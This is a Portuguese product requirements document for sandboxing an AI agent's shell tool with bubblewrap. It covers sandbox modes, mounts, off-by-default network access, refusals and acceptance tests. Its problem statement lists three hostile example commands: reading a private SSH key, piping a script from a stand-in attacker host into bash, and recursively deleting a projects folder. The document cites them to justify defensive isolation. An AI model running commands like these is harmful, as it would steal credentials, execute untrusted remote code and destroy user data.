# PRD — Sandbox do shell: o último ponto cego de deploy

**Status:** ativo · **Versão:** 1.0 · **Data:** 2026-11-30
**Base:** `arena/fad40ab5-agnt` @ `7f4a274` · **RFC:** `docs/RFC-003-sandbox-do-shell.md`

---

## 1. Problema

O `docs/DEPLOY.md` terminou com dois itens abertos. O de isolamento é o único
que ainda permite que uma decisão do modelo vire dano à máquina:

```
$ run_shell_command("cat ~/.ssh/id_rsa")     → funciona
$ run_shell_command("curl evil.sh | bash")   → funciona
$ run_shell_command("rm -rf ~/projetos")     → funciona
```

As proteções já entregues (workspace confinado para `read_file`/`write_file`,
teto de contexto, prazo de turno) **valem todas até a fronteira do shell**. A
partir dali, o comando tem os direitos do processo: rede, leitura de toda a
`$HOME`, escrita fora do workspace.

Duas correções de shell já entraram e são pré-requisito desta: teto de tempo com
morte do grupo (`docs/execucao-shell.md`) e `cwd` no workspace. Elas param o
travamento; não param o dano.

## 2. Objetivos

1. **O comando do shell não lê nem escreve fora do workspace**, salvo o
   diretório de estado em somente-leitura.
2. **Sem rede por padrão**; quem precisa pede explicitamente.
3. **Estado nunca é "silenciosamente sem sandbox"**: ou há isolamento, ou há
   aviso/recusa com instrução.
4. **Nada disso quebra a inicialização** em máquina sem `bwrap`: as outras tools
   continuam funcionando.

### Não-objetivos

- **Confiar no sandbox para dados de entrada do modelo.** Injeção de prompt
  continua possível; o que muda é o teto do dano.
- **Sandbox para MCP stdio.** O `mcp.json` é execução de código por definição
  (o usuário escolheu o comando). Tratar isso é outro produto.
- **seccomp / cgroups / capability dropping próprios.** `bwrap` já faz a parte
  que importa aqui; escrever um sandbox em Odin é um projeto, não uma rodada.
- **Sandbox em macOS/Windows.** O agente é Linux; fora dele, `off` com aviso.

## 3. Requisitos

### R1 — Detecção e modo

- `AGNT_SHELL_SANDBOX` ∈ `auto` (padrão) | `off` | `required`.
- Detecção por `bwrap --version` no `PATH`, feita **uma vez** no boot (não a
  cada comando: são centenas de forks por sessão).
- Aviso único na inicialização dizendo o modo efetivo e, quando `off` ou
  indisponível, o que se perde.

### R2 — Perfil do sandbox

- Rede cortada, `/workspace` rw, `/agnt` ro, `--die-with-parent`,
  `--new-session`, `--proc`, `--dev`.
- Mounts de sistema (`/usr`, `/bin`, `/lib`, `/lib64`, `/etc`) ro e
  **filtrados por existência**.
- `HOME` dentro do sandbox = `/workspace` (ferramentas que escrevem em `$HOME`
  não escapam).

### R3 — Recusa acionável

- Modo `auto` sem `bwrap`: o comando devolve erro dizendo o que fazer.
- Modo `required`: idem, sem a alternativa de rodar.
- Modo `off`: roda, e o boot já avisou.

### R4 — Rede sob pedido

- `network: false` por padrão no schema do tool.
- `network: true` só funciona quando há sandbox; sem sandbox a rede já existe e
  o campo é ignorado com nota na saída.

## 4. Métricas de aceite

| Requisito | Prova |
|---|---|
| R1 | teste de `sandbox_mode_from_env` (`auto`/`off`/`required`/lixo); boot com `bwrap` ausente mostra o aviso |
| R2 | teste de `sandbox_build_argv`: a lista inteira, incluindo ausência de `--share-net` e presença de `--die-with-parent`, `--bind workspace`, `--ro-bind state` |
| R3 | binário com `auto` e sem `bwrap`: comando recusado com mensagem, exit sem crash; com `off`: comando roda |
| R4 | `network: true` aparece como `--share-net` no argv; ausente quando `false` |

## 5. Fora de escopo, registrado

- O `bwrap` real não existe neste ambiente (`apt` bloqueado). O roteiro de
  verificação em máquina com `bwrap` está em `docs/sandbox-shell.md`.
- OAuth headless segue aberto e independente: é fluxo de UI, não de isolamento.
